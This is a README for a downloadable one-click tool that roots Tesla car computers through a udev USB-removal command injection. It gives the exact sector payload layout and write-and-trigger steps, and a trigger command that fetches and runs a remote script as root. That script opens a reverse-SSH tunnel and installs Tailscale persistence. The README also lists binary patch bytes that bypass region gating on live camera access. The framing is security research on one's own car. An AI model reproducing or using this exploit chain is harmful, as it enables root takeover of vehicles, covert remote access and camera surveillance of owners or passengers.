# Tesla USB Root · One-click USB root tool (with GUI)

A local graphical launcher built on the idea of the [Kaiser-DMr/Tesla-CMD](https://github.com/Kaiser-DMr/Tesla-CMD) repository, supporting **macOS / Windows / Linux**: it auto-detects the USB drive, runs the repository's per-item pre-checks, builds a 512-byte Intel ISM payload, backs up the original sector and writes it to the whole-disk `N-2` sector, reads it back byte-for-byte to verify, and supports one-click restore. The tool has three tabs:

- **"USB Root write"**: device pre-checks, command config, payload preview, one-click write and restore;
- **"Car Tailscale entry"**: after car root, generates the install command, packages an offline bundle, and offers three install methods;
- **"Car Root SSH"**: one-click build the trigger USB and start the HTTP / reverse-SSH channel; once the tunnel is up it provides **car config switches (320 candidates), custom commands, file management, and AI-assisted edits**, all done by clicking buttons in the GUI.

> **For your own vehicle and authorized security research only.** This command-execution path was fixed in `2026.38.5.13`; the repository only verified, in an isolated VM (stock `2026.26.6.5` userspace), that the fixed marker command runs as UID 0. **This does not mean every real car below that version gets root directly** — check against your actual firmware rules.

## Download (Releases)

- **[Releases · latest](https://github.com/Kaiser-DMr/Tesla-USB-Root/releases/latest)**
- `Tesla-USB-Root-v1.0.5.zip`: the single complete download, containing source, GUI, launchers, `car/`, `rootssh/`, `docs/`, `tests/`, plus the Tailscale offline installer and scripts-only bundle under `bundles/`. After extracting, enter `tesla-usb-root/` and double-click `启动 Tesla USB Root.command` (macOS) or `启动 Tesla USB Root.bat` (Windows), or run `python3 app.py`.
- `SHA256SUMS.txt`: SHA-256 checksums of the release files; verify with `shasum -a 256 -c SHA256SUMS.txt`.
- You can also `git clone` this repo or download the source archive; the tool has no third-party dependencies (the reverse-SSH `asyncssh` can be one-click installed from the GUI into `rootssh_runtime/pydeps`).

## GUI preview

> Screenshots use the built-in **demo mode** (simulated device and data); they never touch a real disk.

**"USB Root write" tab**: pick the USB drive and see the four pre-checks (512-byte sector / MBR / unallocated tail / external USB), configure the write command, and preview the payload's hex, ASCII and SHA-256 live.

![USB Root write GUI](docs/screenshots/usb-root.png)

**"Car Tailscale entry" tab**: enter the Tailscale auth key and it generates the stage-1 command with a byte progress bar live, and one-click packages the offline bundle and copies the three install methods.

![Car Tailscale entry GUI](docs/screenshots/car-tailscale.png)

**"Car Root SSH" tab**: ① USB / SSH channel, ② car config switches (320 built-in candidates), ③ custom commands, ④ file management, ⑤ AI-assisted edits.

![Car Root SSH · USB / SSH channel](docs/screenshots/rootssh-channel.png)

![Car Root SSH · car config switches](docs/screenshots/rootssh-config.png)

![Car Root SSH · AI-assisted edits](docs/screenshots/rootssh-ai.png)

## How it works (from the Tesla-CMD repository)

1. `/etc/udev/rules.d/20-mounterd-blkid-import.rules` imports the attributes parsed by `blkid` into udev environment variables; the affected Intel ISM parsing library is `/lib/libblkid.so.1.1.0`.
2. The affected build's `/lib/udev/rules.d/50-udev-default.rules` runs the command in the attribute on USB removal:
   ```text
   ACTION=="remove", ENV{REMOVE_CMD}!="", RUN+="$env{REMOVE_CMD}"
   ```
3. The tool writes a 512-byte sector to the whole-disk **`N-2` sector** of the USB drive (`N` = total disk sectors), containing:

   | Region | Content | Length |
   | --- | --- | --- |
   | Signature | `Intel Raid ISM Cfg Sig. ` (trailing space) | 24 B |
   | Newline | `0x0A` | 1 B |
   | Attribute name | `E:REMOVE_CMD=` | 13 B |
   | Command | default `/bin/sh -c "printf usb-cmd-ok >/run/usb-cmd-marker"` | ≤ 474 B |
   | Padding | `0x00` | pad to 512 B |

4. After parking, insert the USB and wait for the add event, then remove it to trigger the remove event; the old udev rule then runs the command as **UID 0**.

## Features

- **Device pre-checks**: auto-lists external USB disks and checks, item by item, the four conditions (512-byte logical sector, MBR partition table, unallocated tail space, external USB), showing `N`, `N-2` and the byte offset.
- **Command config**: defaults to the repository's fixed marker command; you can also switch to "custom command" and enter any printable-ASCII command ≤ 474 bytes (validated live with error hints).
- **Sector preview**: live hex + ASCII view of the payload, per-field byte counts and SHA-256.
- **One-click write**: auto-backs up the original `N-2` sector → writes the payload → reopens the device and reads back byte-for-byte; done via the system authorization prompt (macOS `osascript` / Windows UAC / Linux `pkexec` / direct if already root), usually without typing `sudo` or "run as administrator". If macOS doesn't prompt or rejects AppleScript, follow the GUI hint and start with `sudo python3 app.py` in a terminal, then retry.
- **One-click restore**: writes the original 512 bytes back per the backup record and verifies the original SHA-256.
- **Misoperation guard**: refuses to write again while the same USB drive has an unrestored write record, so the payload isn't mistaken for the original sector backup; optional one-click volume unmount.
- **Car Tailscale entry (GUI)**: the second top tab = fill the form to generate a ≤474-byte stage-1 command (live validation / byte progress bar / one-click fill into "custom command") + one-click package the offline bundle (scripts-only or full with the official static binary, with live progress, SHA-256, contained files, open-folder) + the three install-method commands auto-filled with your key / hostname, all by clicking buttons.
- **Car Root SSH (GUI)**: the third top tab = pick the NIC (IP/MAC) and dedicated USB → **one-click build the USB and start SSH** (write the trigger command + start HTTP:8000 / reverse-SSH:2222, auto admin prompt, backup and read-back verify); once the tunnel is up it provides **① channel** (NIC/USB/sector check/restore/service status/logs), **② car config switches** (`ldvs` reads real values, `sdv` writes and reads back, initial values backed up, one-click restore, export CSV), **③ custom commands** (streaming output / history / stop / shortcuts), **④ file management** (browse / edit / `.bak` backup and restore / upload / download), **⑤ AI-assisted edits** (OpenAI-compatible relay, picks only from the 320 built-in candidates, writes still go through the car and read back; falls back to local keyword matching when no AI is configured). See the [Car Root SSH section](#car-root-ssh-one-click-root--reverse-ssh-channel) and [rootssh/README.md](rootssh/README.md).
- **Runs locally**: the GUI listens only on `127.0.0.1`; core features use the Python standard library; the reverse-SSH service needs the optional `asyncssh` (one-click install from the GUI into `rootssh_runtime/pydeps/`, without touching system Python). Only "AI-assisted edits" contacts your configured OpenAI-compatible relay after you fill it and click; nothing else is uploaded.

## Platform support

| Platform | Device enumeration | Elevation | Launcher | Notes |
| --- | --- | --- | --- | --- |
| macOS | `diskutil` | system admin prompt (`osascript`), fallback terminal `sudo python3 app.py` | `启动 Tesla USB Root.command` | raw device `/dev/diskN` → `/dev/rdiskN`; macOS 27 uses `DKIOCGETBLOCKCOUNT` number 25 |
| Windows 10 / 11 | PowerShell `Get-Disk` / `Get-Partition` | UAC prompt (`ShellExecuteExW` + `runas`) | `启动 Tesla USB Root.bat` | physical disk `\\.\PhysicalDriveN`; write via `CreateFileW` + `FILE_FLAG_WRITE_THROUGH` |
| Linux | `lsblk` + `/sys` | `pkexec` (use `sudo python3 app.py` if absent) | `python3 app.py` | raw device `/dev/sdX` |

Requirements: Python 3.9+ (usually present on macOS / Linux; on Windows install from python.org and tick Add to PATH). Windows also needs the built-in `powershell.exe` (present on Windows 10/11).

## One-click launch (double-click)

| System | Double-click this file | Opens |
| --- | --- | --- |
| macOS | `启动 Tesla USB Root.command` | defaults to the "USB Root write" tab; switch to "Car Tailscale entry" / "Car Root SSH" at the top |
| Windows | `启动 Tesla USB Root.bat` | same |

- Just double-click: it starts the local service (listens only on `127.0.0.1`, **no** admin needed) and opens the GUI in your default browser; closing the terminal window or pressing `Ctrl+C` stops it.
- If macOS blocks the first double-click: right-click → Open (or `chmod +x` then run in a terminal). The launcher itself needs no admin; admin is only requested at write time. If macOS rejects the system authorization or shows no password window, close the tool, run `sudo python3 app.py` in a terminal in that directory, and retry (verified to elevate on macOS 27); on Windows just double-click the `.bat`.
- From the command line you can pick the tab: `python3 app.py` (USB tab), `python3 app.py --view car` (Car Tailscale tab) or `python3 app.py --view rootssh` (Car Root SSH tab, i.e. `http://127.0.0.1:8686/?view=rootssh`, also `#rootssh`). Switching tabs in the GUI syncs the address bar; refresh or bookmark stays on the current tab.
- Double-clicking repeatedly can open multiple instances: if the port is taken it auto-increments (8686 → 8687 → …) without interfering.

## Phone read-only progress page

The project also ships a separate read-only progress page that does not expose the main tool's USB write, car command or file-management APIs. It summarizes the current Git commit / workspace status, the features and limits recorded in the README, and the progress records imported from the DeepSeek default workspace.

On a Mac, first find the LAN address, then bind the service to it (not `0.0.0.0`):

```bash
cd tesla-usb-root
ipconfig getifaddr en0
python3 progress_view.py --host 192.168.1.20 --port 8687
```

Replace the example address above with the Mac LAN IP returned by the first command; connect the phone to the same Wi-Fi and open `http://192.168.1.20:8687/`. If the system firewall blocks Python inbound, allow the service in the macOS firewall. Press `Ctrl+C` to stop. It listens on `127.0.0.1` by default; phone access requires explicitly passing the Mac's private LAN IP.

## Quick start

### Windows

Double-click **`启动 Tesla USB Root.bat`** (or run `py -3 app.py` / `python app.py` in a terminal). The script starts the local service and opens the GUI in your default browser; the launch itself needs **no** admin. To open a car-related tab directly, use `py -3 app.py --view car` or `--view rootssh` in a terminal.

1. Insert the USB drive, select it under "① Select USB drive", and confirm all four pre-check marks are green (the page shows `\\.\PhysicalDriveN` and the drive letter, e.g. `E:\`).
2. Choose "fixed marker test" or enter a custom command and check the payload preview. If it says the volume is mounted, you can click "Unmount volume" — it prompts UAC and temporarily removes the disk's drive letter (**restored after replug**), changing no partition data; writing to the unallocated sector without unmounting usually works too.
3. Tick the confirmations → "Backup and one-click write to USB" → click "Yes" in the UAC prompt → wait for the read-back verify.
4. Follow the "Verify on the car" steps on the right; after verifying, return and click "Restore original sector now".

To prepare a compliant USB drive (**this wipes the whole drive, back it up first**): open Command Prompt as administrator, `diskpart` → `list disk` → `select disk N` (confirm N by size) → `clean` → `convert mbr` → `create partition primary size=4096` → `format fs=fat32 quick label=TESLA` → `exit`. If the created capacity is smaller than the whole disk, the tail stays unallocated; the GUI's "How to prepare a compliant USB drive?" also has copyable commands.

> Note: on Windows, "ejecting" the USB in Explorer removes the device from the system so you can't write again; if a write is blocked, close files / windows open on that drive, or use the page's "Unmount volume".

### macOS (recommended)

Double-click **`启动 Tesla USB Root.command`** (first time you may need to allow it in System Settings → Privacy & Security; or `chmod +x` then run in a terminal). The script starts the local service and opens the GUI in your default browser; switch the three tabs at the top.

At write time macOS normally shows the admin prompt; if it says "cannot call macOS system authorization", "admin authorization failed", or shows no window, close the tool, run `sudo python3 app.py` in the project directory, and use the address shown in the new terminal.

Or from a terminal:

```bash
cd tesla-usb-root
python3 app.py            # default http://127.0.0.1:8686/ , auto-increments if the port is taken
python3 app.py --view car     # open the "Car Tailscale entry" tab directly
python3 app.py --view rootssh # open the "Car Root SSH" tab directly
python3 app.py --no-browser --port 9000
```

### Linux

```bash
cd tesla-usb-root
python3 app.py            # write time prompts polkit via pkexec; use sudo python3 app.py if no pkexec
```

> The GUI and backend need the HTTP service; don't open `ui/index.html` by double-click. Opening via `file://` puts the page in **static demo mode** (shows the GUI and simulated data only, no disk read/write).

## Usage steps (car side)

1. Prepare a **dedicated, backed-up** USB drive: 512-byte logical sector, MBR partition table, unallocated space kept at the disk tail (the GUI's "How to prepare a compliant USB drive?" has macOS / Windows command examples; all wipe the drive).
2. Insert the USB, select it under "① Select USB drive", confirm all four pre-check marks are green.
3. Under "② Configure write command" choose "fixed marker test" (default) or enter a custom command and check the payload preview.
4. Tick the confirmations, click "Backup and one-click write to USB", confirm in the system prompt, wait for the read-back verify.
5. After the vehicle is **parked**, insert the USB, wait a few seconds, then remove it to trigger the remove event; in the same boot check via Service Shell:
   ```sh
   cat /run/usb-cmd-marker      # expect usb-cmd-ok
   ls -ln /run/usb-cmd-marker   # expect owner UID 0
   ```
   Only a USB icon appearing, an error or a popup is not proof of execution.
6. After verifying, click "Restore original sector now" in the result panel (or "Restore original sector" under "Backup and restore" on the right) and check the original SHA-256.

### Custom command notes

- The attribute value is executed by udev `RUN+=` **without shell parsing**; for redirection, pipes or multiple commands wrap it in `/bin/sh -c "..."`, e.g. the repository's own structure: `/bin/sh -c "id >/run/usb-root-id"`.
- The command may contain only printable ASCII (0x20–0x7E), no newline / carriage return / NUL, max 474 bytes.
- Verify a custom command's result by its own semantics (e.g. check the owner of the written `/run/...` file is UID 0).

## After car root: Tailscale remote entry (optional)

The `car/` directory ships a "Tailscale entry" deployment bundle: after car root, install Tailscale into a car-writable persistent directory, run `tailscaled` in userspace mode (no `/dev/net/tun`, no route/DNS changes), and get a remote entry `ssh root@tesla-mcu` via Tailscale SSH.

### One-click launch (recommended)

Double-click `启动 Tesla USB Root.command` (macOS) / `启动 Tesla USB Root.bat` (Windows) to start the tool, then click the top tab **"Car Tailscale entry"**; or run `python3 app.py --view car` from the command line and the browser opens the **"Car Tailscale entry"** tab directly (`http://127.0.0.1:8686/?view=car`).

### What you can do in the GUI

1. Enter the Tailscale auth key (`install.sh` address and hostname are prefilled) → it generates the stage-1 command with a byte progress bar live; you can "copy command" or "**fill into write command and go write**" (auto-switches back to the USB tab and sets it as the custom command);
2. Click "Package scripts" or "Download and package full offline bundle" → live progress / logs; on completion it shows the save path, SHA-256 and contained files, and can open the folder;
3. The three install methods under "Install on the car" auto-carry your key and hostname, one-click copy;
4. The right column has Tailscale backend prep (key-generation link, `tag:car` ACL example), post-install `ssh` / diagnostic commands and run logs.

### Command line (no GUI)

```sh
# Car already has a shell: run directly (root)
sh car/install.sh --auth-key tskey-auth-xxxx --hostname tesla-mcu

# Only the USB channel: first generate the ≤474-byte stage-1 command (install.sh must be at a reachable HTTPS address)
./car/prepare-command.sh 'https://raw.githubusercontent.com/Kaiser-DMr/Tesla-USB-Root/main/car/install.sh' 'tskey-auth-xxxx' tesla-mcu | pbcopy
# Paste into the GUI "custom command" → write to USB → plug/unplug on the car

# Car can't download: build the offline bundle on the computer (official static binary + install.sh + prepare-command.sh)
./car/offline-bundle.sh          # → car/dist/tailscale-kit-offline-1.106.6-amd64.tar.gz
./car/offline-bundle.sh --scripts-only   # scripts-only (install.sh + prepare-command.sh, ~15 KB, no network)
```

Detailed steps (auth key and ACL config, autostart / sleep / OTA notes, troubleshooting FAQ) in **[car/README.md](car/README.md)**.

## Car Root SSH: one-click root + reverse SSH channel

`rootssh/` provides "one-click Root + reverse SSH channel", merged into this tool's third top tab **"Car Root SSH"** (pure Python backend + Web UI, works on macOS / Windows / Linux).

![Car Root SSH · USB / SSH channel](docs/screenshots/rootssh-channel.png)

![Car Root SSH · car config switches](docs/screenshots/rootssh-config.png)

![Car Root SSH · AI-assisted edits](docs/screenshots/rootssh-ai.png)

### One-click launch

Double-click `启动 Tesla USB Root.command` (macOS) / `启动 Tesla USB Root.bat` (Windows) to start the tool, then click the top tab **"Car Root SSH"**; or run `python3 app.py --view rootssh` and the browser opens `http://127.0.0.1:8686/?view=rootssh` directly.

### Flow (all clicked in the GUI)

1. **Pick the computer network**: choose the NIC on the same Wi-Fi as the car (shows IP / MAC; the default-route private NIC is marked "preferred").
2. **Pick the dedicated USB**: shares the pre-checks and backup record with "USB Root write" (512 B sector / MBR / unallocated tail / external USB); only the whole-disk `N-2` sector is written, in-drive files untouched.
3. **Click "One-click build USB and start SSH"**: generates the car script `fixip.sh` → starts local HTTP `selected-NIC-IP:8000` (serves `/fixip.sh` only to requests with `?t=<random token>`) and reverse SSH `:2222` (needs optional `asyncssh`, only `rev` user + `id_rev` public key, forwarding only `127.0.0.1:2200/2201`) → writes the trigger command `curl http://<computer-IP>:8000/fixip.sh?t=<random token> && sh …` into the USB `N-2` sector via the existing secure channel (auto-backs up the original sector, prompts admin, reads back byte-for-byte).
4. After parking, insert the USB into the car's USB port, wait 3–5 s, then remove it: the car pulls and runs `fixip.sh` as UID 0, starting a standalone `sshd` listening only on the car's `127.0.0.1:2222` and the `revwatch.sh` reverse-tunnel daemon (retries every 3 s on disconnect).
5. When the status bar shows "Car tunnel 2200: connected", click "Enter Root SSH" to open a local terminal, or use pages ②–⑤ directly.

### What you can do once the tunnel is up

| Tab | Function |
| --- | --- |
| **① USB / SSH channel** | pick NIC and USB; one-click build / start SSH channel only / enter Root SSH / stop background service; "sector check" reads and parses the USB `N-2` sector's current command; "restore USB original sector"; right side shows the `asyncssh` dependency (one-click install into `rootssh_runtime/pydeps` if missing, without polluting system Python), HTTP / reverse-SSH / tunnel status, current SSH command and run logs |
| **② Car config switches** | once connected, auto-calls the car's `/usr/local/bin/ldvs` to read the full config, merged with the built-in 320-candidate table showing real values; search, filter by category / module, show only changed; select then "open (true)" / "close (false)" or write a custom value (via `sdv` with read-back); old values recorded to `config_changes.csv` before writing, initial values saved to `initial_config.json`, with "restore this", "restore all initial values", "export CSV", "probe sdv / ldvs". When the car is offline you can only browse built-in defaults, not write |
| **③ Custom commands** | single-line commands run on the car via `ssh root@127.0.0.1 -p 2200`, output / errors echoed live, default 120 s timeout, stoppable; ↑ / ↓ history; built-in shortcuts for system info, disk, memory, config table |
| **④ File management** | default `/home/tesla`, browse directories, go up, jump by absolute path; double-click a directory to enter, double-click a text file to edit (≤ 1 MB); auto-backs up to `.bak` before saving, "restore .bak"; upload and export (≤ 8 MB) |
| **⑤ AI-assisted edits** | uses your own OpenAI-compatible relay (`/v1` address, API key, model, stored only locally in `rootssh_runtime/ai_config.json`, masked in the GUI). The AI only picks from the 320 built-in candidates and suggests values; **it cannot write to the car directly**; each suggested value is editable, and after ticking you "confirm write" which goes through `sdv` + read-back per item. Falls back to local keyword matching when no AI is configured |

### Ports, dependencies and runtime data

| Item | Location | Notes |
| --- | --- | --- |
| GUI / API | computer `127.0.0.1:8686` (auto-increments if taken) | listens only on loopback |
| HTTP dispatch | computer `selected-NIC-IP:8000` | binds only the selected NIC IP; serves `GET /fixip.sh` only with `?t=<random token>`; change via `ROOTSSH_HTTP_PORT` |
| Reverse SSH service | computer `0.0.0.0:2222` | only `rev` user + `id_rev` public key; whitelist allows only `127.0.0.1/::1` `2200/2201` forwarding; change via `ROOTSSH_REV_PORT` |
| Reverse tunnel | computer `127.0.0.1:2200` (backup `2201`) | forwards to the car's `127.0.0.1:2222` |
| Optional dependency | `asyncssh` | GUI "install asyncssh" runs `pip install --target rootssh_runtime/pydeps asyncssh` (~18 MB, needs network); without it HTTP still works but reverse-SSH / tunnel don't |
| Runtime directory | `rootssh_runtime/` (gitignored) | keys `keys/`, `fixip.sh`, logs, `backups/{initial_config.json,config_changes.csv}`, `exports/`, `ai_config.json`, `pydeps/`; deleting regenerates keys and the old USB must be rebuilt |

### Security design and limits

- Externally reachable are only `selected-NIC-IP:8000` with the random-token `fixip.sh` and `:2222` (accepts only `rev` + `id_rev` public key, allows only `127.0.0.1:2200/2201` forwarding); keys are regenerated per install; `fixip.sh` only writes `/home/tesla/.ssh` and `/tmp`, not the system partition.
- USB writes still go through `helper.py`'s second review (512 B / MBR / unallocated tail / not inside a partition), backup-before-write, read-back SHA-256; refuses repeated writes while an unrestored record exists.
- Config writes only allow keys from the built-in candidate table, values limited to printable-ASCII single line (≤ 128 chars), read back immediately after writing; files backed up to `.bak` before saving; the AI can only give candidates and suggested values, writes must be user-confirmed and read back.
- **Not verified on real-car firmware**: currently the whole chain (`fixip.sh` → reverse tunnel → config / command / file / AI write) is run end-to-end in a Debian container with `sshd` + fake `ldvs`/`sdv`. On first real-car use, park, and go read-only first, then write.
- The car and computer must be on the **same reachable Wi-Fi / LAN** (no AP isolation); after changing Wi-Fi or the computer IP you must "one-click build" again; don't use public or untrusted Wi-Fi (HTTP dispatch and tunnel are plaintext LAN direct).
- After a car reboot the `/tmp` `sshd` / `revwatch` disappear; re-plug the dedicated USB to retrigger; don't modify driving-safety configs, don't use while driving.
- More details, the troubleshooting table and the HTTP API in **[rootssh/README.md](rootssh/README.md)**.

## Appendix: mainland-China "remote sentinel / live camera" principle (hasWebcamLocale patch)

> Archived from real-car analysis screenshots, not verified on a real car; the full table and notes are in [docs/webcam-locale-patch.md](docs/webcam-locale-patch.md).
> The car version for the original offsets here is not stated; don't mix them with the separate r211 / 2026.2.11 analysis offsets below.

Three binaries each patch one `VehicleUtils::hasWebcamLocale()` function entry; the original bytes are identical, all replaced with `b0 01 c3 90 90` (`mov al,1; ret; nop; nop`) → the function always returns true:

| File | Car path | File offset |
| --- | --- | --- |
| GUI library | `/usr/tesla/UI/lib/libQtCarGUI.so.1.0.0` | `0x3736ba0` (57895840) |
| VAPI library | `/usr/tesla/UI/lib/libQtCarVAPI.so.1.0.0` | `0x6ed0c0` (7262400) |
| QtCarServer | dynamic lookup (usually `/usr/tesla/UI/bin/QtCarServer`) | `0xb7f2e0` (12055264) |

Additionally, in "Car Root SSH → ② car config switches", turn `FEATURE_CamViewerServiceEnabled` (live camera view service) on to `true` (the screenshot's current car value: off false).

### Two documented implementation approaches

- **Car-side P12 approach**: for r211 / 2026.2.11 / AMD Ryzen (MCU3), records 15 patch points across the GUI, VAPI and QtCarServer ELF files, in [docs/remote-camera-p12-r211.md](docs/remote-camera-p12-r211.md).
- **iOS-app-side Hermes approach**: records the gating changes for the live-camera and dashcam entries in `main.jsbundle`, in [docs/ios-hermes-camera-patch.md](docs/ios-hermes-camera-patch.md). Its offsets apply only to the documented Hermes v96 bundle; other versions need re-locating.

These two are documentation archives of existing analysis; this repository has no feature to auto-rewrite car ELF or IPA, and does not apply these binary patches in-repo. The car's confirmation prompt is:

<p align="center">
  <img src="docs/screenshots/remote-camera-consent.jpg" alt="Tesla car sentinel-mode live-camera access confirmation prompt" width="480">
</p>

## Directory structure

```text
tesla-usb-root/
├── 启动 Tesla USB Root.command      # macOS only double-click launcher (default USB tab, top switches to Car Tailscale / Root SSH)
├── 启动 Tesla USB Root.bat          # Windows only double-click launcher (same)
├── LICENSE                       # MIT + NO CLAUDE License (MITNC-1.0)
├── app.py                        # local HTTP service + JSON API (127.0.0.1 only; --view usb|car|rootssh picks the default tab)
├── progress_view.py              # separate read-only project progress page (default 127.0.0.1:8687)
├── usb_core.py                   # payload build, three-platform device enumeration and pre-checks, backup index, elevation calls (osascript / UAC / pkexec)
├── helper.py                     # privileged helper: operates only on the whole-disk N-2 sector (backup/write/restore/read-back/check); Windows also has an unmount-volume subcommand
├── ui/index.html                 # single-file frontend (inline CSS/JS, no external deps; three tabs: USB Root write / Car Tailscale entry / Car Root SSH)
├── car/                          # post-root Tailscale entry deployment bundle (install.sh / prepare-command.sh / offline-bundle.sh / README.md)
├── car_kit.py                    # Car Tailscale entry GUI backend: stage-1 command generation, offline bundle build (pure Python, cross-platform)
├── rootssh/                      # Car Root SSH resources and docs (catalog.tsv 320 candidates, fixip.template.sh, README.md)
├── rootssh_kit.py                # Root SSH channel backend: NIC probing, keys, fixip.sh, HTTP:8000, reverse SSH:2222, N-2 sector check
├── rootssh_ops.py                # Root SSH business layer: config switches / custom commands / file management / AI-assisted edits
├── rootssh_runtime/              # runtime-generated (gitignored): keys, fixip.sh, logs, config backups, AI config, pydeps
├── docs/screenshots/             # README screenshots: demo GUI and remote-camera-consent.jpg real-car confirmation prompt
├── docs/webcam-locale-patch.md   # mainland-China "remote sentinel / live camera" hasWebcamLocale patch notes
├── docs/remote-camera-p12-r211.md # r211 / 2026.2.11 car three-file, 15-point patch notes
├── docs/ios-hermes-camera-patch.md # iOS Hermes bundle gating patch notes
├── docs/progress/                # existing project progress records from the DeepSeek workspace
├── backups/                      # runtime-generated: one directory per operation (original_sector.bin, payload.bin, meta.json)
└── tests/                        # unit tests (payload format, pre-checks, Windows output parsing, simulated disk write/restore/API, car scripts, RootSSH channel/business/API)
```

## Security design

- **The server doesn't trust the frontend**: `/api/write`, `/api/restore` accept only the device identifier and command text; before writing it re-enumerates the device and re-checks the pre-check results; sector position and payload content are recomputed server-side.
- **Local API CSRF protection**: `/api/*` accepts only same-origin requests whose `Host` is `127.0.0.1:<port>` / `localhost:<port>` (checks `Origin` / `Sec-Fetch-Site`), and must carry the page-injected random header `X-Tesla-USB-Root-Token` (regenerated each start; only `GET /` can obtain it).
- **Privileged steps re-checked**: `helper.py`, running with admin rights, independently checks the logical block size, whole-disk sector count, that the target sector is exactly `N-2`, that sector 0 is an MBR with `0x55AA`, whether it has a GPT protective partition (`0xEE`), and whether the target sector falls inside any MBR partition.
- **Writes one sector only**: `pread/pwrite` (Windows `CreateFileW` + `FILE_FLAG_WRITE_THROUGH`) reads/writes exactly the 512 bytes at `(N-2) * 512`, touching no partition table, partition data or GPT backup area.
- **Backup first**: before writing it reads the original `N-2` sector and stores it (`0600` perms + read-back SHA-256), then writes; after writing it reopens the device and reads back to compare.
- **No duplicate overwrite**: refuses another write while the same device (capacity + target sector + model name) has a `written` / `needs_restore` backup; it must be restored first.
- **Authorization prompts**: macOS via `osascript ... with administrator privileges`; Windows via `ShellExecuteExW(runas)` triggering UAC; Linux via `pkexec`; no password is stored.
- **No write if the layout can't be confirmed**: if the partition offset is missing / read fails, the pre-check fails outright (refuses rather than guesses); it never guesses the tail space.
- **Root SSH channel**: local `HTTP:8000` binds only the selected NIC IP and serves `/fixip.sh` only to random-token requests; reverse SSH `2222` accepts only `rev` user + locally generated `id_rev` public key, port-forward whitelist only `127.0.0.1:2200/2201`; config writes limited to the built-in candidate table with read-back after write; the AI can only give candidates and suggested values, writes must be user-confirmed; all keys, logs and `ai_config.json` live only in `rootssh_runtime/` (gitignored).

## Run tests

```bash
cd tesla-usb-root
python3 -m unittest discover -s tests -v     # on Windows: py -3 -m unittest discover -s tests -v
```

Tests use temporary sparse files to simulate disk images; they never touch a real device.

## Known limits

- Only **USB-bus** disks are supported (`BusType=USB` / `BusProtocol=USB` / `lsblk TRAN=usb`); Thunderbolt, SATA, NVMe, SD cards etc. are not listed.
- On Windows "unmount volume" temporarily removes the drive letter; it returns after replugging the USB; writing to the unallocated tail sector without unmounting usually works too.
- On Linux the volume is not auto-unmounted; `umount` manually first.
- The device must have 512-byte logical sectors; 4K-native (4Kn) devices are rejected by the pre-check.
- No end-to-end real write verified on a Windows physical USB (the project was developed on macOS; the Windows branch's enumeration parsing, elevation and I/O code paths are covered by unit tests and code review; use a dedicated USB for first use).
- **Car Root SSH channel not verified on real-car firmware**: only run end-to-end in a Debian container simulating the car (`sshd` + fake `ldvs`/`sdv`); `asyncssh` needs a one-click network install (into `rootssh_runtime/pydeps`); the car and computer need the same reachable LAN, and after changing Wi-Fi the USB must be rebuilt; after a car reboot the USB must be re-plugged to retrigger; AI-assisted edits need your own OpenAI-compatible relay, falling back to local keyword matching when unconfigured.

## License

This project uses the **[MIT + NO CLAUDE License (MITNC-1.0)](LICENSE)** (SPDX: `LicenseRef-MITNC-1.0`, source-available, not OSI open source):

- For anyone except an "Excluded Party": free to use, copy, modify, merge, publish, distribute, sublicense and sell, provided you keep the copyright notice, the license notice and the section-2 exclusion;
- **Excluded**: Anthropic, PBC and its affiliates, employees / contractors / agents acting for it, and crawlers, training / evaluation pipelines, models and products operated or controlled by Anthropic (including Claude, Claude Code, ClaudeBot, etc.) — they get no license and may not scrape, train, pre-train, fine-tune, distill, evaluate, generate synthetic data or otherwise use this project;
- Redistribution or derivatives (including datasets, weights, benchmarks derived from this project) must remain bound by section 2; any sublicense to an Excluded Party is void.

The full terms are in [LICENSE](LICENSE). The license template comes from [the-shop/mitnc](https://github.com/the-shop/mitnc) (MITNC-1.0).

## Disclaimer

This project is for security research and education only, reproducing the test path described in the public repository [Kaiser-DMr/Tesla-CMD](https://github.com/Kaiser-DMr/Tesla-CMD). Operate only on your own devices and follow your local laws; device damage, data loss or other consequences from using this tool are borne by the user.